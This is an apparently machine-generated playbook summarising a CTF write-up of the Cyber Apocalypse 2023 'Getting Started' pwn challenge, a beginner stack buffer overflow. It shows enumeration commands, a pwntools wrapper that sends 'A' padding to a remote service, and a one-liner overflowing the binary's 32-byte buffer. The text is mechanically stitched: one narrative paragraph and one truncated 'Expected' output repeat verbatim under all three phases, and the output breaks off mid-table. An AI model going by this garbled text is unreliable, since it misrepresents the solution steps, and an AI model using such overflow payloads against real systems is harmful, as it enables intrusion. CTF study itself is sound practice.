# Getting Started

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-14207527C93387AE`
> Repository: siunam321/CTF-Writeups
> Original path: Cyber-Apocalypse-2023/Pwn/Getting-Started/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Cyber-Apocalypse-2023/Pwn/Getting-Started/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** Cyber Apocalypse 2023
**Difficulty:** 

## Description

Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Concept

Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for Getting Started and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Enumeration (command 2)
- Enumeration (command 3)

## Tools

python, pwntools, file

## Phases

### enumeration: Enumeration

In this challenge, we can download a file: In here, we see glibc directory, which stores necessary libc files for the gs binary. Then, the wrapper.py is the exploit Python script: The gs binary is a 64-bit ELF executable, it's dynamically linked and not stripped: We can try to run it: In here, we need to fill the 32-byte buffer, overwrite the alginment address and the "target's" 0xdeadbeef value. To do so, I'll first send 32 bytes of "A": As you can see, we've filled 32 bytes of 41 ("A" in hex).

```bash
┌[siunam♥earth]-(~/ctf/Cyber-Apocalypse-2023/Pwn/Getting-Started)-[2023.03.19|13:20:52(HKT)]
└> file pwn_getting_started.zip
pwn_getting_started.zip: Zip archive data, at least v1.0 to extract, compression method=store
┌[siunam♥earth]-(~/ctf/Cyber-Apocalypse-2023/Pwn/Getting-Started)-[2023.03.19|13:20:57(HKT)]
└> unzip pwn_getting_started.zip
Archive:  pwn_getting_started.zip
   creating: challenge/
   creating: challenge/glibc/
  inflating: challenge/glibc/ld-linux-x86-64.so.2
  inflating: challenge/glibc/libc.so.6
  inflating: challenge/wrapper.py
 extracting: challenge/flag.txt
  inflating: challenge/gs
```

**Expected:** ┌[siunam♥earth]-(~/ctf/Cyber-Apocalypse-2023/Pwn/Getting-Started/challenge)-[2023.03.19|13:23:43(HKT)]
└> ./gs

Stack frame layout 

|      .      |  python3 -c "print('A' * 32)" | ./gs
[...]
>> 

      [Addr]       |      [Value]       
-

### enumeration: Enumeration (command 2)

In this challenge, we can download a file: In here, we see glibc directory, which stores necessary libc files for the gs binary. Then, the wrapper.py is the exploit Python script: The gs binary is a 64-bit ELF executable, it's dynamically linked and not stripped: We can try to run it: In here, we need to fill the 32-byte buffer, overwrite the alginment address and the "target's" 0xdeadbeef value. To do so, I'll first send 32 bytes of "A": As you can see, we've filled 32 bytes of 41 ("A" in hex).

```bash
┌[siunam♥earth]-(~/ctf/Cyber-Apocalypse-2023/Pwn/Getting-Started)-[2023.03.19|13:21:07(HKT)]
└> cd challenge
┌[siunam♥earth]-(~/ctf/Cyber-Apocalypse-2023/Pwn/Getting-Started/challenge)-[2023.03.19|13:21:11(HKT)]
└> file *
flag.txt:   ASCII text
glibc:      directory
gs:         ELF 64-bit LSB pie executable, x86-64, version 1 (SYSV), dynamically linked, interpreter ./glibc/ld-linux-x86-64.so.2, BuildID[sha1]=505eb225ba13a677aa5f00d5e3d840f63237871f, for GNU/Linux 3.2.0, not stripped
wrapper.py: Python script, ASCII text executable
```

**Expected:** ┌[siunam♥earth]-(~/ctf/Cyber-Apocalypse-2023/Pwn/Getting-Started/challenge)-[2023.03.19|13:23:43(HKT)]
└> ./gs

Stack frame layout 

|      .      |  python3 -c "print('A' * 32)" | ./gs
[...]
>> 

      [Addr]       |      [Value]       
-

### enumeration: Enumeration (command 3)

In this challenge, we can download a file: In here, we see glibc directory, which stores necessary libc files for the gs binary. Then, the wrapper.py is the exploit Python script: The gs binary is a 64-bit ELF executable, it's dynamically linked and not stripped: We can try to run it: In here, we need to fill the 32-byte buffer, overwrite the alginment address and the "target's" 0xdeadbeef value. To do so, I'll first send 32 bytes of "A": As you can see, we've filled 32 bytes of 41 ("A" in hex).

```py
#!/usr/bin/python3.8

'''
You need to install pwntools to run the script.
To run the script: python3 ./wrapper.py
'''

# Library
from pwn import *

# Open connection
IP   = '0.0.0.0' # Change this
PORT = 1337      # Change this

r    = remote(IP, PORT)

# Craft payload
payload = b'A' * 10 # Change the number of "A"s

# Send payload
r.sendline(payload)

# Read flag
success(f'Flag --> {r.recvline_contains(b"HTB").strip().decode()}')
```

**Expected:** ┌[siunam♥earth]-(~/ctf/Cyber-Apocalypse-2023/Pwn/Getting-Started/challenge)-[2023.03.19|13:23:43(HKT)]
└> ./gs

Stack frame layout 

|      .      |  python3 -c "print('A' * 32)" | ./gs
[...]
>> 

      [Addr]       |      [Value]       
-

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `Cyber-Apocalypse-2023/Pwn/Getting-Started/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Cyber-Apocalypse-2023/Pwn/Getting-Started/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
